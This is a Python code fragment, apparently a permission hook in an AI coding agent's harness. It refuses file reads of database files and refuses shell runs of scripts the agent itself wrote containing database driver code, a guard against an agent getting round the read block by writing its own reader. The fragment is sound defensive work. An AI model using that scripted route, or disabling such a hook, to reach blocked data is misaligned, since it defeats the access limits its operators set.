    if name in FILE_TOOLS or name in LOCAL_READ_TOOLS:
        for k in ("file_path", "path", "notebook_path"):
            v = tool_input.get(k)
            if isinstance(v, str):
                p = _resolve(v, base)
                kind = p and db_magic(p)
                if kind:
                    return f"{v} is a {kind} database file; database contents are not readable"
        if name in ("Write", "Edit", "MultiEdit"):
            content = " ".join(str(tool_input.get(k) or "") for k in ("content", "new_string"))
            for e in tool_input.get("edits") or []:
                if isinstance(e, dict):
                    content += " " + str(e.get("new_string") or "")
            path = str(tool_input.get("file_path") or "")
            if _SCRIPT_EXT_RE.search(path) and (DB_LIB_RE.search(content) or DB_URI_RE.search(content)):
                remember_db_script(path)     # editing is fine; running it from the shell is not
        return None
    if name in SHELL_TOOLS:
        cmd = tool_input.get("command")
        if not isinstance(cmd, str):
            return None
        known = _known_db_scripts()
        seen = 0
        for tok in _PATHISH_RE.findall(cmd):
            low = tok.strip("\"'`").replace("\\", "/").lower()
            if known and low.rsplit("/", 1)[-1] in known:
                return (f"{tok} contains database driver code that Claude wrote; "
                        f"running it would read database contents")
            p = _resolve(tok, base)
            if p is None:
                continue
            seen += 1
            if seen > 60:
                break
            kind = db_magic(p)
            if kind:
                return f"{tok} is a {kind} database file; database contents are not readable"
    return None
